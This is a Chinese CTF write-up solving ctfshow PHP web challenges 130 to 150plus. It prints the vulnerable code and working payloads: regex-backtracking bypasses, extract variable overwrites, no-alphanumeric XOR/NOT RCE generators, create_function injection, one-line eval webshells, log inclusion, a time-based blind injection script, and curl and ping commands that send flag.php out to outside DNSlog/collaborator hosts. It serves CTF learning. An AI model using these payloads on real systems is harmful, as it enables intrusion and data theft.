highlight_file(__FILE__);
include("flag.php");
if(isset($_POST['f'])){
    $f = $_POST['f'];
​
    if(preg_match('/.+?ctfshow/is', $f)){
        die('bye!');
    }
    if(stripos($f, 'ctfshow') === FALSE){
        die('bye!!');
    }
​
    echo $flag;
​
}
```

.+?表示匹配任意字符一个或则多个 .*? 表示匹配任意字符0个或多个

匹配前面的子表达式一次或多次。 ? 匹配前面的子表达式零次或一次，或指明一个非贪婪限定符。 /i不区分大小写 /s 匹配任何空白字符，包括空格、制表符、换页符等等。 题中整个正则表达式的意思就是，以任意一个或多个字符开头，遇到ctfshow就匹配，不区分大小写，不能有任何空白字符。

即ctfshow前面不能有任何字符

php特性：

preg_match不识别数组，否则返回false，匹配一次返回1，没有返回0

if(0 === flase)返回值为false0不是强等于false的

stripos()函数对数组不识别，遇到数组会返回false

```
?f=ctfshow
?f=ctfshow[]
也可以进行目录溢出
import requests
url="xxxxxxxxxxxxxxx"
data={
    'f':'very'*250000+'ctfshow'
}
r=requests.post(url,data=data)
print(r.text)
```

## Web 131

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
include("flag.php");
if(isset($_POST['f'])){
    $f = (String)$_POST['f'];
​
    if(preg_match('/.+?ctfshow/is', $f)){
        die('bye!');
    }
    if(stripos($f,'36Dctfshow') === FALSE){
        die('bye!!');
    }
​
    echo $flag;
​
}
```

正则表达式溢出： 大概意思就是在php中正则表达式进行匹配有一定的限制，超过限制直接返回false

```
import requests
url="xxxxxxxxxxxxxxx"
data={
    'f':'very'*250000+'36Dctfshow'
}
r=requests.post(url,data=data)
print(r.text)
```

## Web 132

dirsearch扫一下出现/robots.txt有个/admin得到源码

```
<?php
​
#error_reporting(0);
include("flag.php");
highlight_file(__FILE__);
​
​
if(isset($_GET['username']) && isset($_GET['password']) && isset($_GET['code'])){
    $username = (String)$_GET['username'];
    $password = (String)$_GET['password'];
    $code = (String)$_GET['code'];
​
    if($code === mt_rand(1,0x36D) && $password === $flag || $username ==="admin"){

        if($code == 'admin'){
            echo $flag;
        }

    }
}
```

mt_rand()：使用 Mersenne Twister 算法生成随机整数。相比较于rand()函数其速度更快

`&&`：需要前面和后面的条件都为true，才会返回true

`||`：只需要满足其中任意一个就行了

&&比||优先级高

考察php中&&和||运算符应用，对于“与”（&&） 运算： x && y 当x为false时，直接跳过，不执行y； 对于“或”（||） 运算 ： x||y 当x为true时，直接跳过，不执行y。

```
?username=admin&code=admin&password=
```

## Web 133

```
 <?php
​
error_reporting(0);
highlight_file(__FILE__);
//flag.php
if($F = @$_GET['F']){
    if(!preg_match('/system|nc|wget|exec|passthru|netcat/i', $F)){
        eval(substr($F,0,6));
    }else{
        die("6个字母都还不够呀?!");
    }
}
```

只能读取前面6个字符去执行命令，禁止了命令执行的函数，并且没有写入权限。可能利用就比较可能 但是，如果我们传递的参数就是`$F`本身，会不会发生变量覆盖？ 那我们来一个简单的测试,

```
我们传递?F=`$F`;+sleep 3好像网站确实sleep了一会说明的确执行了命令
**那为什么会这样？**
因为是我们传递的`$F`;+sleep 3。先进行substr()函数截断然后去执行eval()函数
这个函数的作用是执行php代码，``是shell_exec()函数的缩写，然后就去命令执行。
而$F就是我们输入的`$F`;+sleep 3 使用最后执行的代码应该是
``$F`;+sleep 3`,就执行成功
这里可能有点绕，慢慢理解
```

构造?F=`$F` ;ls / ?F=`$F` ;tac /f*但是没回显

```
我利用的在线工具https://app.requestbin.net/
curl -F 将flag文件上传到Burp的 Collaborator Client （ Collaborator Client 类似DNSLOG，其功能要比DNSLOG强大，主要体现在可以查看 POST请求包以及打Cookies）
?F=`$F`;+curl -X POST -F xx=@flag.php  cyqc8gjz1wg0000b0v0ggxmsrjayyyyyb.oast.pro
```

![](./images/01.webp)

实际是DNSlog外带

## Web 134

```
 <?php

highlight_file(__FILE__);
$key1 = 0;
$key2 = 0;
if(isset($_GET['key1']) || isset($_GET['key2']) || isset($_POST['key1']) || isset($_POST['key2'])) {
    die("nonononono");
}
@parse_str($_SERVER['QUERY_STRING']);
extract($_POST);
if($key1 == '36d' && $key2 == '36d') {
    die(file_get_contents('flag.php'));
}
```

补充知识点

```
四个变量的介绍：

1.$_SERVER["QUERY_STRING"]

说明：查询(query)的字符串

2.$_SERVER["REQUEST_URI"]

说明：访问此页面所需的URI

3.$_SERVER["SCRIPT_NAME"]

说明：包含当前脚本的路径

4.$_SERVER["PHP_SELF"]

说明：当前正在执行脚本的文件名
```

看到extract()看到就想到是变量覆盖

```
定义：extract() 函数从数组中将变量导入到当前的符号表。该函数使用数组键名作为变量名，使用数组键值作为变量值。针对数组中的每个元素，将在当前符号表中创建对应的一个变量，返回成功设置的变量数目。
语法：extract(array,extract_rules,prefix)
	//array:必须，规定用于准换的数组
  //extract_rules：可选,函数将检查每个键名是否为合法的变量名，同时也检查和符号表中已存在的变量名是否冲突。对不合法和冲突的键名的处理将根据此参数决定。默认设置EXTR_OVERWRITE，有冲突则覆盖。
  //prefix:该参数规定了前缀。前缀和数组键名之间会自动加上一个下划线，可选。
```

parse_str是对get请求进行的内容解析成变量。例如传递?a=1，执行后就是$a=1那么相对的，传递‘ POST‘，就是对‘ _POST`进行赋值，正好就可以绕过if条件对post的限制。

```
对_POST进行extract
?_POST[key1]=36d&_POST[key2]=36d
//刚好   key1=36d&key2=36d
```

## Web 135

```
 <?php

error_reporting(0);
highlight_file(__FILE__);
//flag.php
if($F = @$_GET['F']){
    if(!preg_match('/system|nc|wget|exec|passthru|bash|sh|netcat|curl|cat|grep|tac|more|od|sort|tail|less|base64|rev|cut|od|strings|tailf|head/i', $F)){
        eval(substr($F,0,6));
    }else{
        die("师傅们居然破解了前面的，那就来一个加强版吧");
    }
}
```

133的加强版，用重定向去读flag

```
?F=`$F` ;nl flag.php>1.txt（重定向读取）
其他
?F=`$F` ;cp flag.php 1.txt
?F=`$F` ;mv flag.php 1.txt
官方做法：
`$F`;+ping `cat flag.php|awk 'NR==2'`.6x1sys.dnslog.cn
#通过ping命令去带出数据，然后awk NR一排一排的获得数据
```

## Web 136

```
 <?php
error_reporting(0);
function check($x){
    if(preg_match('/\\$|\.|\!|\@|\#|\%|\^|\&|\*|\?|\{|\}|\>|\<|nc|wget|exec|bash|sh|netcat|grep|base64|rev|curl|wget|gcc|php|python|pingtouch|mv|mkdir|cp/i', $x)){
        die('too young too simple sometimes naive!');
    }
}
if(isset($_GET['c'])){
    $c=$_GET['c'];
    check($c);
    exec($c);
}
else{
    highlight_file(__FILE__);
}
?>
```

exec相当于system

试ls，但是一片空白没有东西

学新东西Linux的tee命令

```
tee命令主要被用来向standout(标准输出流，通常是命令执行窗口）输出的同时也将内容输出到文件
常见用例： tee file //覆盖
tee -a file //追加
tee - //输出到标准输出两次 tee - - //输出到标准输出三次
tee file1 file2 - //输出到标准输出两次,并写到那两个文件中
ls | tee file
另：把标准错误也被tee读取 ls “*” 2>&1 | tee ls.txt
```

```
?c=ls / | tee 1
?c=tac /f149_15_h3r3 | tee 1
```

## Web 137

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
class ctfshow
{
    function __wakeup(){
        die("private class");
    }
    static function getFlag(){
        echo file_get_contents("flag.php");
    }
}
​
​
call_user_func($_POST['ctfshow']);
```

```
要调用类内部的方法，静态的
->用于动态语境处理某个类的某个实例
​
::可以调用一个静态的、不依赖于其他初始化的类方法
```

```
ctfshow=ctfshow::getflag
```

## Web 138

```
 <?php
​
error_reporting(0);
highlight_file(__FILE__);
class ctfshow
{
    function __wakeup(){
        die("private class");
    }
    static function getFlag(){
        echo file_get_contents("flag.php");
    }
}
​
if(strripos($_POST['ctfshow'], ":")>-1){
    die("private function");
}
​
call_user_func($_POST['ctfshow']);
```

call_user_func(array($classname, ‘say_hello’)); 这时候会调用 classname中的 say_hello方法

```
ctfshow[]=ctfshow&ctfshow[]=getFlag
```

## Web 139

```
 <?php
error_reporting(0);
function check($x){
    if(preg_match('/\\$|\.|\!|\@|\#|\%|\^|\&|\*|\?|\{|\}|\>|\<|nc|wget|exec|bash|sh|netcat|grep|base64|rev|curl|wget|gcc|php|python|pingtouch|mv|mkdir|cp/i', $x)){
        die('too young too simple sometimes naive!');
    }
}
if(isset($_GET['c'])){
    $c=$_GET['c'];
    check($c);
    exec($c);
}
else{
    highlight_file(__FILE__);
}
?>
```

```
import requests
import time
import string
​
str = string.ascii_letters + string.digits + "-" + "{" + "}" + "_" + "~"    # 构建一个包含所有字母和数字以及部分符号的字符串，符号可以自己加
result = ""          # 初始化一个空字符串，用于保存结果
​
#获取多少行
for i in range(1, 99):
    key = 0   #用于控制内层循环(j)的结束
​
    #不break的情况下，一行最多几个字符
    for j in range(1, 99):
        if key == 1:
            break
        for n in str:       #n就是一个一个的返回值
            payload = "if [ `ls /|awk 'NR=={0}'|cut -c {1}` == {2} ];then sleep 3;fi".format(i, j, n)   #{n}是占位符
            #print(payload)
            url = "xxxxxx?c=" + payload
            try:
                requests.get(url, timeout=(2.5, 2.5))   #设置超时时间为 2.5 秒,包括连接超时和读取超时，超时就是之前sleep 3了。
​
            # 如果请求发生异常，表示条件满足，将当前字符 n 添加到结果字符串中，并结束当前内层循环
            except:
                result = result + n
                print(result)
                break
            if n == '~':    #str的最后一位，“~”不常出现，用作结尾
                key = 1
    # 在每次获取一个字符后，将一个空格添加到结果字符串中，用于分隔结果的不同位置
    result += " "
​
​
​
​
import requests
import time
import string
​
str = string.digits + string.ascii_lowercase + "-" + "_" + "~"# 题目过滤花括号，这里就不加了
result = ""
for j in range(1, 99):
    for n in str:
        payload = "if [ `cat /f149_15_h3r3 |cut -c {0}` == {1} ];then sleep 3;fi".format(j, n)
        # print(payload)
        url = "http://89e3e82d-d133-4a9e-a883-790d41e8a3b8.challenge.ctf.show?c=" + payload
        try:
            requests.get(url, timeout=(2.5, 2.5))
        except:
            result = result + n
            print(result)
            break
        if n=="~":
            result = result + "花括号"
​
```

# Web 140

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['f1']) && isset($_POST['f2'])){
    $f1 = (String)$_POST['f1'];
    $f2 = (String)$_POST['f2'];
    if(preg_match('/^[a-z0-9]+$/', $f1)){
        if(preg_match('/^[a-z0-9]+$/', $f2)){
            $code = eval("return $f1($f2());");
            if(intval($code) == 'ctfshow'){
                echo file_get_contents("flag.php");
            }
        }
    }
}
```

松散比较==

|  | **`true`** | **`false`** | `1` | `0` | `-1` | `"1"` | `"0"` | `"-1"` | **`null`** | `[]` | `"php"` | `""` |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| **`true`** | **`true`** | **`false`** | **`true`** | **`false`** | **`true`** | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** |
| **`false`** | **`false`** | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`true`** | **`true`** | **`false`** | **`true`** |
| `1` | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `0` | **`false`** | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`true`** | **`false`** | **`false`*** | **`false`*** |
| `-1` | **`true`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `"1"` | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `"0"` | **`false`** | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `"-1"` | **`true`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** |
| **`null`** | **`false`** | **`true`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`true`** | **`false`** | **`true`** |
| `[]` | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`true`** | **`false`** | **`false`** |
| `"php"` | **`true`** | **`false`** | **`false`** | **`false`*** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** |
| `""` | **`false`** | **`true`** | **`false`** | **`false`*** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`true`** |

严格比较===

|  | **`true`** | **`false`** | `1` | `0` | `-1` | `"1"` | `"0"` | `"-1"` | **`null`** | `[]` | `"php"` | `""` |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| **`true`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `1` | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `0` | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `-1` | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `"1"` | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `"0"` | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** |
| `"-1"` | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** | **`false`** |
| **`null`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** | **`false`** |
| `[]` | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** | **`false`** |
| `"php"` | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** | **`false`** |
| `""` | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`false`** | **`true`** |

**`0==“字符串”` 返回的是TRUE**

intval会将非数字字符转换为0，也就是说 `intval('a')==0 intval('.')==0 intval('/')==0`

分析代码

正则表达式要求 f1 和 f2 只能是数字和小写字母，$f2() 被视为一个函数调用，$f1 作为函数名调用 $f2() 的返回值，最后进行弱比较，由于 ‘ctfshow’ 转换为整数是 0，因此条件实际上是检查 intval($code) 是否为 0

```
payload：
f1=system&f2=system   # 布尔值 false
f1=md5&f2=phpinfo   # 字母开头的字符串
f1=usleep&f2=usleep   # usleep() 没有返回值，调用 usleep() 将导致 eval() 返回 null。当 null 传递给 intval() 时，返回值是 0。
```

# Web 141

```
<?php
​
#error_reporting(0);
highlight_file(__FILE__);
if(isset($_GET['v1']) && isset($_GET['v2']) && isset($_GET['v3'])){
    $v1 = (String)$_GET['v1'];
    $v2 = (String)$_GET['v2'];
    $v3 = (String)$_GET['v3'];
​
    if(is_numeric($v1) && is_numeric($v2)){
        if(preg_match('/^\W+$/', $v3)){
            $code =  eval("return $v1$v3$v2;");
            echo "$v1$v3$v2 = ".$code;
        }
    }
}
```

if(preg_match(‘/^\W+$/’, $v3)) 来检查变量 $v3 的值是否完全由非单词字符组成 PHP中，数字是可以和命令进行一些运算的，例如 1-phpinfo();、1-phpinfo()-1;是可以正常执行的

所以说是无字母数字RCE，利用取反脚本（按位取反）

我自己这边用PHPstrom没法输入，用cmd运行

```
C:\Users\ASUS\PhpstormProjects\untitled1>php input.php
[+]your function: system
[+]your command: ls
[*] (~%8C%86%8C%8B%9A%92)(~%93%8C);
```

```
C:\Users\ASUS\PhpstormProjects\untitled1>php input.php
[+]your function: system
[+]your command: tac f*
[*] (~%8C%86%8C%8B%9A%92)(~%8B%9E%9C%DF%99%D5);
```

```
?v1=1&v3=-(~%8C%86%8C%8B%9A%92)(~%8B%9E%9C%DF%99%D5)-&v2=1
```

# Web 142

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
if(isset($_GET['v1'])){
    $v1 = (String)$_GET['v1'];
    if(is_numeric($v1)){
        $d = (int)($v1 * 0x36d * 0x36d * 0x36d * 0x36d * 0x36d);
        sleep($d);
        echo file_get_contents("flag.php");
    }
}
```

sleep($d); 是 PHP 中的一个函数调用，该函数会使当前脚本暂停执行指定的秒数。这里的 $d 是一个变量，表示需要让脚本等待的秒数

可以看到$d是乘法且v1必须是数字，所以直接传0就OK了，这样就会暂停0秒

```
v1=0
另外加一句：0和0x0绕过 这里绕过因为是因为当成了8进制和16进制
```

# Web 143

```
<?php
​
highlight_file(__FILE__);
if(isset($_GET['v1']) && isset($_GET['v2']) && isset($_GET['v3'])){
    $v1 = (String)$_GET['v1'];
    $v2 = (String)$_GET['v2'];
    $v3 = (String)$_GET['v3'];
    if(is_numeric($v1) && is_numeric($v2)){
        if(preg_match('/[a-z]|[0-9]|\+|\-|\.|\_|\||\$|\{|\}|\~|\%|\&|\;/i', $v3)){
                die('get out hacker!');
        }
        else{
            $code =  eval("return $v1$v3$v2;");
            echo "$v1$v3$v2 = ".$code;
        }
    }
}
```

过滤了无数字字母，过滤了取反同时还过滤了加减等符号

这边借鉴其他师傅的异或脚本

```
<?php
​
/*author yu22x*/
​
$myfile = fopen("xor_rce.txt", "w");
$contents="";
for ($i=0; $i < 256; $i++) {
    for ($j=0; $j <256 ; $j++) {
​
        if($i<16){
            $hex_i='0'.dechex($i);
        }
        else{
            $hex_i=dechex($i);
        }
        if($j<16){
            $hex_j='0'.dechex($j);
        }
        else{
            $hex_j=dechex($j);
        }
        $preg = '/[a-z]|[0-9]|\+|\-|\.|\_|\||\$|\{|\}|\~|\%|\&|\;/i'; //根据题目给的正则表达式修改即可
        if(preg_match($preg , hex2bin($hex_i))||preg_match($preg , hex2bin($hex_j))){
            echo "";
        }
​
        else{
            $a='%'.$hex_i;
            $b='%'.$hex_j;
            $c=(urldecode($a)^urldecode($b));
            if (ord($c)>=32&ord($c)<=126) {
                $contents=$contents.$c." ".$a." ".$b."\n";
            }
        }
​
    }
}
fwrite($myfile,$contents);
fclose($myfile);
```

```
import urllib
from sys import *
import os
def action(arg):
   s1=""
   s2=""
   for i in arg:
       f=open("xor_rce.txt","r")
       while True:
           t=f.readline()
           if t=="":
               break
           if t[0]==i:
               #print(i)
               s1+=t[2:5]
               s2+=t[6:9]
               break
       f.close()
   output="(\""+s1+"\"^\""+s2+"\")"
   return(output)

while True:
   param=action(input("\n[+] your function：") )+action(input("[+] your command："))+";"
   print(param)
```

![](./images/02.webp)

```
GET:
?v1=1&&v3=*("%0c%06%0c%0b%05%0d"^"%7f%7f%7f%7f%60%60")("%0b%01%03%00%06%00"^"%7f%60%60%20%60%2a")*&v2=1
```

# Web 144

```
 <?php
​
highlight_file(__FILE__);
if(isset($_GET['v1']) && isset($_GET['v2']) && isset($_GET['v3'])){
    $v1 = (String)$_GET['v1'];
    $v2 = (String)$_GET['v2'];
    $v3 = (String)$_GET['v3'];
​
    if(is_numeric($v1) && check($v3)){
        if(preg_match('/^\W+$/', $v2)){
            $code =  eval("return $v1$v3$v2;");
            echo "$v1$v3$v2 = ".$code;
        }
    }
}
​
function check($str){
    return strlen($str)===1?true:false;
}
```

改一下传参的位置就OK，可继续用什么的payload，多了一步对v3的检查，检查v3字符串长度是否为1，用运算符即可

```
?v1=1&v2=("%0c%06%0c%0b%05%0d"^"%7f%7f%7f%7f%60%60")("%0b%01%03%00%06%00"^"%7f%60%60%20%60%2a")&v3=-
```

# Web 144

```
 <?php
​
highlight_file(__FILE__);
if(isset($_GET['v1']) && isset($_GET['v2']) && isset($_GET['v3'])){
    $v1 = (String)$_GET['v1'];
    $v2 = (String)$_GET['v2'];
    $v3 = (String)$_GET['v3'];
    if(is_numeric($v1) && is_numeric($v2)){
        if(preg_match('/[a-z]|[0-9]|\@|\!|\+|\-|\.|\_|\$|\}|\%|\&|\;|\<|\>|\*|\/|\^|\#|\"/i', $v3)){
                die('get out hacker!');
        }
        else{
            $code =  eval("return $v1$v3$v2;");
            echo "$v1$v3$v2 = ".$code;
        }
    }
}
```

^异或被禁了，但是还可以取反，或

—被ban了，可以用位运算符|作命令的拼接

```
?v1=1&v3=|(~%8C%86%8C%8B%9A%92)(~%8B%9E%9C%DF%99%D5)|&v2=1
```

也可以用三元运算符（?::）

```
?v1=1&v2=1&v3=?(~%8C%86%8C%8B%9A%92)(~%8B%9E%9C%DF%99%93%9E%98%D1%8F%97%8F):
```

# Web 146

```
<?php
​
highlight_file(__FILE__);
if(isset($_GET['v1']) && isset($_GET['v2']) && isset($_GET['v3'])){
    $v1 = (String)$_GET['v1'];
    $v2 = (String)$_GET['v2'];
    $v3 = (String)$_GET['v3'];
    if(is_numeric($v1) && is_numeric($v2)){
        if(preg_match('/[a-z]|[0-9]|\@|\!|\:|\+|\-|\.|\_|\$|\}|\%|\&|\;|\<|\>|\*|\/|\^|\#|\"/i', $v3)){
                die('get out hacker!');
        }
        else{
            $code =  eval("return $v1$v3$v2;");
            echo "$v1$v3$v2 = ".$code;
        }
    }
}
```

把：过滤了，就说明三元运算符用不了了呗，但是管|什么事呢

```
?v1=1&v2=1&v3=|(~%8C%86%8C%8B%9A%92)(~%8B%9E%9C%DF%99%93%9E%98%D1%8F%97%8F)||
```

# Web 147

```
<?php
​
highlight_file(__FILE__);
​
if(isset($_POST['ctf'])){
    $ctfshow = $_POST['ctf'];
    if(!preg_match('/^[a-z0-9_]*$/isD',$ctfshow)) {
        $ctfshow('',$_GET['show']);
    }
​
}
```

`^`：匹配字符串的开头。 `$`：匹配字符串的结尾，确保整个字符串符合规则

`/i`不区分大小写

`/s`匹配任何不可见字符，包括空格、制表符、换页符等等，等价于`[\f\n\r\t\v]` `/D`如果使用$限制结尾字符,则不允许结尾有换行

```
create_function() 是 PHP 中一个曾经用于创建匿名函数的函数，不过该函数在 PHP 7.2.0 版本中已被弃用，并在 PHP 8.0.0 版本中被移除
​
string create_function    ( string $args   , string $code   )
​
string $args 参数部分
string $code 方法代码部分
​
举例：
​
create_function('$name','echo $fname."sss"')
类似于：
​
function fT($name) {
  echo $fname."sss";
}
```

在PHP的命名空间默认为\，所有的函数和类都在\这个命名空间中，如果直接写函数名function_name()调用，调用的时候其实相当于写了一个相对路径；而如果写\function_name()这样调用函数，则其实是写了一个绝对路径。如果你在其他namespace里调用系统类，就必须写绝对路径这种写法

所以用`/`就可以绕过匹配

```
GET:?show=}system('tac f*');//
POST:ctf=%5ccreate_function（%5c就是`/`）
```

解释一下为什么要用`}`,是因为利用create_function函数时，会生成匿名函数，所以要用`}`闭合前面的`}`，所以才能执行命令，就是存在命令注入漏洞，而后面的`//`就是用来闭合匿名函数后面的`}`的，以此可以完美执行我们想要执行的代码命令

# Web 148

```
 <?php
​
include 'flag.php';
if(isset($_GET['code'])){
    $code=$_GET['code'];
    if(preg_match("/[A-Za-z0-9_\%\\|\~\'\,\.\:\@\&\*\+\- ]+/",$code)){
        die("error");
    }
    @eval($code);
}
else{
    highlight_file(__FILE__);
}
​
function get_ctfshow_fl0g(){
    echo file_get_contents("flag.php");
}
```

没过滤异或（使用其他师傅的脚本）

生成可用字典

```
<?php

//或
function orRce($par1, $par2){
    $result = (urldecode($par1)|urldecode($par2));
    return $result;
}

//异或
function xorRce($par1, $par2){
    $result = (urldecode($par1)^urldecode($par2));
    return $result;
}

//取反
function negateRce(){
    fwrite(STDOUT,'[+]your function: ');

    $system=str_replace(array("\r\n", "\r", "\n"), "", fgets(STDIN));

    fwrite(STDOUT,'[+]your command: ');

    $command=str_replace(array("\r\n", "\r", "\n"), "", fgets(STDIN));

    echo '[*] (~'.urlencode(~$system).')(~'.urlencode(~$command).');';
}

//mode=1代表或，2代表异或，3代表取反
//取反的话，就没必要生成字符去跑了，因为本来就是不可见字符，直接绕过正则表达式
function generate($mode, $preg='/[0-9]/i'){
    if ($mode!=3){
        $myfile = fopen("rce.txt", "w");
        $contents = "";

        for ($i=0;$i<256;$i++){
            for ($j=0;$j<256;$j++){
                if ($i<16){
                    $hex_i = '0'.dechex($i);
                }else{
                    $hex_i = dechex($i);
                }
                if ($j<16){
                    $hex_j = '0'.dechex($j);
                }else{
                    $hex_j = dechex($j);
                }
                if(preg_match($preg , hex2bin($hex_i))||preg_match($preg , hex2bin($hex_j))){
                    echo "";
                }else{
                    $par1 = "%".$hex_i;
                    $par2 = '%'.$hex_j;
                    $res = '';
                    if ($mode==1){
                        $res = orRce($par1, $par2);
                    }else if ($mode==2){
                        $res = xorRce($par1, $par2);
                    }

                    if (ord($res)>=32&ord($res)<=126){
                        $contents=$contents.$res." ".$par1." ".$par2."\n";
                    }
                }
            }

        }
        fwrite($myfile,$contents);
        fclose($myfile);
    }else{
        negateRce();
    }
}
generate(2,'/[A-Za-z0-9_\%\\|\~\'\,\.\:\@\&\*\+\- ]+/');
//1代表模式，后面的是过滤规则
```

生成payload

```
# -*- coding: utf-8 -*-

def action(arg):
    s1 = ""
    s2 = ""
    with open("rce.txt", "r") as f:
        lines = f.readlines()
        for i in arg:
            for line in lines:
                if line.startswith(i):
                    s1 += line[2:5]
                    s2 += line[6:9]
                    break
    output = "(\"" + s1 + "\"^\"" + s2 + "\")"
    return output

while True:
    function_input = input("\n[+] 请输入你的函数：")
    command_input = input("[+] 请输入你的命令：")
    param = action(function_input) + action(command_input)
    print("\n[*] 构造的Payload:", param)
```

```
?code=("%08%02%08%09%05%0d"^"%7b%7b%7b%7d%60%60")("%09%01%03%01%06%0c%01%07%01%0b%08%0b"^"%7d%60%60%21%60%60%60%60%2f%7b%60%7b");
code=$哈="`{{{"^"?<>/";${$哈}[哼](${$哈}[嗯]);&哼=system&嗯=tac f*
其实也是利用异或构造
"`{{{"^"?<>/"; 异或出来的结果是 _GET
```

异或很重要

# Web 149

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
​
$files = scandir('./');
foreach($files as $file) {
    if(is_file($file)){
        if ($file !== "index.php") {
            unlink($file);
        }
    }
}
​
file_put_contents($_GET['ctf'], $_POST['show']);
​
$files = scandir('./');
foreach($files as $file) {
    if(is_file($file)){
        if ($file !== "index.php") {
            unlink($file);
        }
    }
}
```

`unlink()` 函数的主要作用是删除文件，它的本质是对底层系统调用的封装，允许你在 PHP 脚本中直接删除文件系统中的文件

`is_file()` 函数用于判断指定的路径是否指向一个存在的普通文件。普通文件指的是那些不是目录、符号链接等其他类型文件系统对象的文件

`file_put_contents()` 函数用于把一个字符串写入文件中

`scandir('./');`：扫描当前目录，并返回目录中的文件和文件夹名的数组

`foreach($files as $file) { ... }`：遍历数组中的每一个文件

分析代码就是只能存在index.php这个文件，其他的都会被删除，那么忘index.php中写入一句话木马就行

```
?ctf=php://filter/write=convert.base64-decode/resource=index.php
show=PD9waHAgQGV2YWwoJF9QT1NUWycxJ10pOz8+
后面发现可以更简单
?ctf=index.php
show=<?php eval($_POST[a]);?>
```

条件竞争：

```
?ctf=1.php
show=<?php system('tac /c*');?>
一直写入就行
```

# Web 150

```
<?php
​
include("flag.php");
error_reporting(0);
highlight_file(__FILE__);
​
class CTFSHOW{
    private $username;
    private $password;
    private $vip;
    private $secret;
​
    function __construct(){
        $this->vip = 0;
        $this->secret = $flag;
    }
​
    function __destruct(){
        echo $this->secret;
    }
​
    public function isVIP(){
        return $this->vip?TRUE:FALSE;
        }
    }
​
    function __autoload($class){
        if(isset($class)){
            $class();
    }
}
​
#过滤字符
$key = $_SERVER['QUERY_STRING'];
if(preg_match('/\_| |\[|\]|\?/', $key)){
    die("error");
}
$ctf = $_POST['ctf'];
extract($_GET);
if(class_exists($__CTFSHOW__)){
    echo "class is exists!";
}
​
if($isVIP && strrpos($ctf, ":")===FALSE){
    include($ctf);
}
```

看见`extract($_GET)`就想到变量覆盖，用它来导入GET中的变量，必须满足VIP为true，即?isVIP=3

`strrpos($ctf,":")===FALSE`要求不能有`:`

利用日志文件注入

```
?isVIP=3
<?php eval($_POST[1]);?>
ctf=/var/log/nginx/access.log&1=system('tac f*');
```

# Web 150plus

```
 <?php
​
include("flag.php");
error_reporting(0);
highlight_file(__FILE__);
​
class CTFSHOW{
    private $username;
    private $password;
    private $vip;
    private $secret;
​
    function __construct(){
        $this->vip = 0;
        $this->secret = $flag;
    }
​
    function __destruct(){
        echo $this->secret;
    }
​
    public function isVIP(){
        return $this->vip?TRUE:FALSE;
        }
    }
​
    function __autoload($class){
        if(isset($class)){
            $class();
    }
}
​
#过滤字符
$key = $_SERVER['QUERY_STRING'];
if(preg_match('/\_| |\[|\]|\?/', $key)){
    die("error");
}
$ctf = $_POST['ctf'];
extract($_GET);
if(class_exists($__CTFSHOW__)){
    echo "class is exists!";
}
​
if($isVIP && strrpos($ctf, ":")===FALSE && strrpos($ctf,"log")===FALSE){
    include($ctf);
}
```

把log也给禁了，不愧是plus，日志包含显然行不通了

```
extract($_GET);在GET中取出所有键值对（传__CTFSHOW__的话就会使得ta变为一个类）
